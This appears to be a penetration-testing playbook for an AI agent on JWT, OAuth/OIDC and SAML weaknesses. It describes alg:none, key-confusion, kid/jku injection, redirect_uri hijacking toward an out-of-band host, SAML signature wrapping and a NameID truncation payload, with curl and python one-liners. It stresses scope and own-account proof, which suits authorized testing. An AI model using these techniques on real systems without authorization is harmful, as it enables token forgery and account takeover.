---
name: vuln-jwt-oauth
description: "Test token-based authentication: JWT structure and signature handling (alg, kid, jku, key confusion), OAuth/OIDC flow weaknesses (redirect_uri, state, PKCE, token leakage) and SAML assertions, forbidden claims validated end to end against your own test identity. Proof-first: a forged token for your own account carrying the engagement marker, never another user's session. Triggers: 'jwt', 'jku', 'kid injection', 'alg none', 'oauth', 'oidc', 'openid', 'redirect_uri', 'pkce', 'state parameter', 'implicit flow', 'saml', 'sso', 'claim confusion', 'audience'."
attack: [T1190, T1078, T1550]
cwe: [CWE-347, CWE-287, CWE-601]
wstg: [WSTG-ATHN-04, WSTG-SESS-02]
last_reviewed: 2026-12-15
risk: high
intensity: [stealth, balanced, aggressive]
---

# JWT, OAuth/OIDC and SAML

`vuln-auth-session` covers cookie sessions, password reset and lockout. This playbook
covers the token layer: a JSON Web Token, an OAuth/OIDC authorization flow, or a SAML
assertion. It does not repeat basic session testing and it does not cover authorization
decisions made after authentication — that is `vuln-idor` and `vuln-bfla`.

The rule that shapes every phase: a forged token proves the finding only for an account
you control. A token that opens *someone else's* session is data theft, not a proof.

## Preconditions

- Engagement initialized (`engagement-start`), target in `scope.txt`
- Two controlled test accounts (one privileged within the test tenant, one plain), or one
  account plus a client-named test tenant; the account names are recorded in `metadata.json`
- An auth profile carrying the test account's cookie or token:
  `python scripts/kratos-auth.py set app --cookie '<value>'` then
  `KRATOS_AUTH=app kx '<command>'`
- The image's `python3` and `curl`; `jwt_tool` is not in the core image, so the phases use
  small python3 one-liners instead of assuming a tool

## Phases

### Phase 1 — Map the token layer

Find where tokens are issued and how they are carried.

```bash
# discovery documents and JWKS are unauthenticated by design
docker exec kratos-tools bash -lc 'curl -s https://TARGET/.well-known/openid-configuration | python3 -m json.tool'
docker exec kratos-tools bash -lc 'curl -s https://TARGET/.well-known/jwks.json | python3 -m json.tool'
```

Record: issuer, audience, signing algorithms advertised, `id_token_signing_alg_values_supported`,
whether `authorization_code` and `refresh_token` grants are offered, and which endpoints the
app actually uses (login, callback, refresh, logout).

```bash
# capture one login response and keep the tokens for analysis
docker exec kratos-tools bash -lc 'curl -s -i -c /workspace/logs/jwt/cookies.txt -X POST https://TARGET/api/login -H "Content-Type: application/json" --data "{\"username\":\"TESTUSER\",\"password\":\"TESTPASS\"}"' | tee /workspace/logs/jwt/login.txt
```

### Phase 2 — Decode and annotate

```bash
docker exec kratos-tools bash -lc 'python3 -c "import base64,json,sys; t=open(\"/workspace/logs/jwt/token.txt\").read().strip().split(\".\"); [print(json.dumps(json.loads(base64.urlsafe_b64decode(p+\"=\"*(-len(p)%4))),indent=1)) for p in t[:2]]"'
```

Write down `alg`, `kid`, `aud`, `iss`, `exp`, `sub`, and every custom claim the app trusts.
A claim the *server* reads but the *client* can set is the interesting one: roles, tenant,
`email_verified`, `scope`, `act`.

### Phase 3 — Signature and header handling

Test in this order; each step uses a token for the test account only.

1. **`alg: none`** — re-encode the header with `"alg":"none"`, drop the signature, replay.
2. **Algorithm confusion** — only with the public key in hand: sign an HS256 token using the
   published public key bytes as the HMAC secret.
3. **`kid` injection** — point `kid` at a path or URL you control; the proof is a *server-side
   fetch* arriving at your OOB domain (`vuln-ssrf` harness), not a working token.
4. **`jku` / `x5u`** — point at a JWKS you host; a token signed with your key that the server
   accepts is the finding.
5. **Claim tampering with no signature check** — flip `role` or `tenant` and replay.

```bash
python scripts/kratos-oob.py init --domain ENGID.oast.example
docker exec kratos-tools bash -lc 'curl -s -o /dev/null -w "%{http_code}\n" https://TARGET/api/me -H "Authorization: Bearer EYJ..."'
```

### Phase 4 — OAuth / OIDC flow weaknesses

Each check is read from a single authorization request; none of them needs a victim.

- **`redirect_uri` matching** — try a prefix, a path traversal, a subdomain, an extra query
  parameter, and a registered host with a `@` or `#` suffix. A code delivered to a host you
  control is the finding; you are the client in that flow.
- **`state`** — absent, static, or not bound to the session? Record it; CSRF on the callback is
  provable against your own account.
- **PKCE** — public client without `code_challenge`, or a `plain` challenge accepted.
- **Implicit / hybrid response types** — token in the fragment, leaked through `Referer`.
- **Token leakage** — code or token in the URL, in logs, or forwarded to a third-party host.
- **Mix-up** — issue a token for audience A and replay it at service B.

```bash
docker exec kratos-tools bash -lc 'curl -s -i "https://TARGET/oauth/authorize?response_type=code&client_id=TESTCLIENT&redirect_uri=https://ENGID.oast.example/cb&scope=openid&state=123"'
```

### Phase 5 — SAML (only if the engagement uses it)

- XXE in the assertion (delegate the parser half to `vuln-xxe`)
- Signature wrapping: move the signed assertion and insert your own
- `Recipient` / `Audience` / `NotOnOrAfter` not validated
- Comment truncation in the NameID (`admin@example.com<!---->.evil`)

Prove with your own test identity: a modified assertion naming the test account, not another
user.

### Phase 6 — Lifecycle

Refresh-token rotation, logout invalidation, password-change invalidation, and token reuse
after revocation. A token that still works after logout is a finding with a timestamped pair
of requests as evidence.

## Expected output

A working forged token (marker claim, test account), an accepted `redirect_uri` pointing at
the engagement's OOB host, or a documented lifecycle failure. Signature checks that hold are
recorded as `E0-negative`, not as findings.

## Evidence

Save under `.pentest/engagement/<target>/evidence/vuln-jwt-oauth-<object>/`:

- `request.txt` / `response.txt` — the accepted forged token and the 200 that used it
- `token.txt` — the decoded header and payload of both the original and the forged token
- `README.md` — exact commands, the account used, and what each result proves

Never store a token belonging to anyone but the engagement's test accounts.

## PoC

**Proof-first policy — default to a benign marker, then continue as the finding and scope require.**

- Default proof: a token for the test account with `"pwned": "pwned-<engagement_id>"`, accepted
  by a protected endpoint (`200` plus the marker in the response body).
- For `jku`/`kid`: a DNS or HTTP hit on `<engagement_id>.<oob-domain>` proving the server fetched
  attacker-controlled material.
- A marker is the cheapest unambiguous evidence, not a ceiling.

## Continuation

- Forged privileged token on the test tenant → route to `vuln-bfla` and `vuln-idor` to test what
  that role can reach; condition: target in `scope.txt`, test account only.
- Token accepted across services by audience → `vuln-idor` for the resource boundary.
- `kid`/`jku` fetch reaching internal addresses → `vuln-ssrf`.
- Continuation is authorized by the engagement record, not by a chat message.

## Next phase

- → `vuln-auth-session` (cookie and password-reset layer, if not yet covered)
- → `vuln-cors-csrf` (token exposed to a cross-origin read)
- → `report-generation` when testing is complete

## Definition of done

- [ ] Token architecture mapped; JWT signature/header attacks proven for own-account marker; OAuth redirect/PKCE/state recorded.
- [ ] Scope-cited evidence under `evidence/` and an entry in `findings.md` (or a recorded negative probe); coverage state updated.

## Limitations

- Forged tokens only for own account/marker, never another user's session; redirect/PKCE results depend on AS configuration.

## References

- PortSwigger — JWT attacks: https://portswigger.net/web-security/jwt
- OWASP WSTG — Testing for authentication / session management: https://owasp.org/www-project-web-security-testing-guide/
- RFC 8725 — JWT Best Current Practices: https://www.rfc-editor.org/rfc/rfc8725
- OAuth 2.0 Security Best Current Practice: https://www.rfc-editor.org/rfc/rfc9700
